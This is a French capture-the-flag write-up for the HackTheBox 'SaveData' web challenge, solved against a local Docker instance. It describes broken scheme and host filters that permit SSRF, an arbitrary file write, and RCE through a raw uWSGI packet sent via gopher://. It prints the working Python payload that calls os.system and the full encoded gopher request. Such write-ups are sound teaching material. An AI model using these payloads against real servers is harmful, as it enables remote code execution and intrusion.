# Writeup — IOI SaveData

**Catégorie :** web
**Cible :** `http://127.0.0.1:1337/` (instance Docker locale, `build-docker.sh` → `-p 1337:80`)
**Flag :** `HTB{f4k3_fl4g_f0r_t3st1ng}` *(placeholder local — voir note en bas)*

## Résumé

« IOI SaveGame Manager » (auteur `rayhan0x01`, challenge HTB **SaveData**) est une appli Flask servie par uWSGI derrière nginx. L'import de profil fait une requête côté serveur (SSRF via pycurl) avec des filtres de `scheme`/`host` cassés. En parlant au socket uWSGI interne (`127.0.0.1:5000`) via `gopher://`, on injecte un paquet uWSGI brut qui force le chargement d'un fichier Python arbitraire (variable magique `UWSGI_FILE`), écrit au préalable via `/update`. Ce payload exécute le binaire setuid `/readflag` et déverse le flag dans un profil lisible publiquement. Chaîne de 4 bugs → RCE.

## Reconnaissance

- Flask + `uWSGI 2.0.21` + nginx, Python 3.8 (`Dockerfile`, `requirements.txt`).
- uWSGI (`challenge/uwsgi.ini`) écoute en interne sur `socket = 127.0.0.1:5000` (plugin python3), tourne en `www-data`.
- Endpoints (`challenge/application/blueprints/routes.py`) :
  - `GET /profiles/<id>` → `send_file` du JSON (lecture).
  - `POST /profiles/<id>/update` → écrit **le corps brut** dans `profiles/<id>.json` (écriture arbitraire sur profils existants).
  - `POST /profiles/import` → récupère une URL via `get_profile()` (SSRF).
- Flag root-only : `/root/flag` (owner root) + binaire `/readflag` **setuid 4755** (`setuid(0); system("cat /root/flag")`). Le dossier `profiles/` appartient à `www-data` → inscriptible par l'appli.

## Vulnérabilité (dans le code)

Tout est dans `challenge/application/util.py` (`get_profile`) :

1. **Filtre de scheme inopérant** :
   ```python
   if not filter(lambda x: scheme in x, ('http',' https')):
   ```
   `filter(...)` renvoie toujours un objet truthy → `not filter(...)` vaut toujours `False`. **Tous les schemes passent** (`file://`, `gopher://`, …).

2. **Filtre de host contournable (SSRF localhost)** :
   ```python
   domain = urlparse(url).hostname
   elif domain and not domain == 'ioi-corp.local':
   ```
   Avec **un seul slash** après le scheme — `gopher:/127.0.0.1:5000/...` — `urlparse()` ne voit pas d'autorité `//` et renvoie `hostname=None`, donc le `elif` est court-circuité (`domain` falsy). Pourtant **libcurl se connecte bien à `127.0.0.1:5000`**. (La CVE-2023-24329 par espace de tête est inutile : la libcurl 7.64 présente rejette les octets de contrôle.)

3. **Écriture de fichier** (`routes.py`, `/profiles/<id>/update`) : le corps est écrit tel quel dans `profiles/<id>.json` → on y stocke un module Python/WSGI.

4. **RCE via variable magique uWSGI** : le paquet uWSGI brut injecté par gopher définit `UWSGI_FILE=/app/profiles/IOI-655321.json`, ce qui fait charger/exécuter ce fichier comme application. Subtilité : il faut un `SCRIPT_NAME` **non vide** (ex. `/pwn`) sinon la requête matche l'app déjà montée (id 0, `wsgi:app`) et `UWSGI_FILE` est ignoré.

## Exploitation

1. **Écrire le payload** dans un profil inscriptible :
   `POST /profiles/IOI-655321/update`
   ```json
   {"profileData": "import os\nos.system('/readflag > /app/profiles/IOI-987655.json 2>&1')\ndef application(e, s):\n    s('200 OK', [('Content-Type', 'text/plain')])\n    return [b'pwned']\n"}
   ```

2. **Déclencher via SSRF gopher** vers le socket uWSGI :
   `POST /profiles/import`
   ```json
   {"profileURL": "gopher:/127.0.0.1:5000/_%00%FD%00%00%0A%00UWSGI_FILE%1D%00%2Fapp%2Fprofiles%2FIOI-655321.json%0B%00SCRIPT_NAME%04%00%2Fpwn%0C%00QUERY_STRING%00%00%0E%00REQUEST_METHOD%03%00GET%0B%00REQUEST_URI%04%00%2Fpwn%09%00PATH_INFO%01%00%2F%0F%00SERVER_PROTOCOL%08%00HTTP%2F1.1%0B%00SERVER_NAME%09%00localhost%0B%00SERVER_PORT%04%005000%09%00HTTP_HOST%0E%00127.0.0.1%3A5000%0B%00REMOTE_ADDR%09%00127.0.0.1"}
   ```
   (La réponse `401 Not a valid save data file` est normale : le payload n'est pas du JSON.) uWSGI charge le fichier, exécute `/readflag` (setuid root) et déverse le flag dans `IOI-987655.json`.

3. **Lire le flag** : `GET /profiles/IOI-987655` → contient la sortie de `/readflag`.

## Flag

```
HTB{f4k3_fl4g_f0r_t3st1ng}
```

> Note d'honnêteté : la chaîne complète a bien abouti à la RCE et à la lecture du fichier flag, mais uniquement contre l'**instance Docker locale**, où `flag.txt` est le placeholder `HTB{f4k3_fl4g_f0r_t3st1ng}`. Aucun vrai flag HTB n'a été capturé ici — sur l'instance distante officielle, le même exploit renverrait le flag réel.

## Fichiers clés

- `/home/felix/Downloads/ctf/web_ioi_savedata/challenge/application/util.py` — `get_profile()` : filtres scheme/host cassés (SSRF).
- `/home/felix/Downloads/ctf/web_ioi_savedata/challenge/application/blueprints/routes.py` — `/update` (écriture arbitraire) et `/import` (déclencheur SSRF).
- `/home/felix/Downloads/ctf/web_ioi_savedata/challenge/uwsgi.ini` — socket interne `127.0.0.1:5000` (cible de la SSRF, RCE `UWSGI_FILE`).
- `/home/felix/Downloads/ctf/web_ioi_savedata/config/readflag.c` — binaire setuid root lisant `/root/flag`.
- `/home/felix/Downloads/ctf/web_ioi_savedata/Dockerfile` — `/readflag` setuid 4755, `profiles/` chown `www-data`.
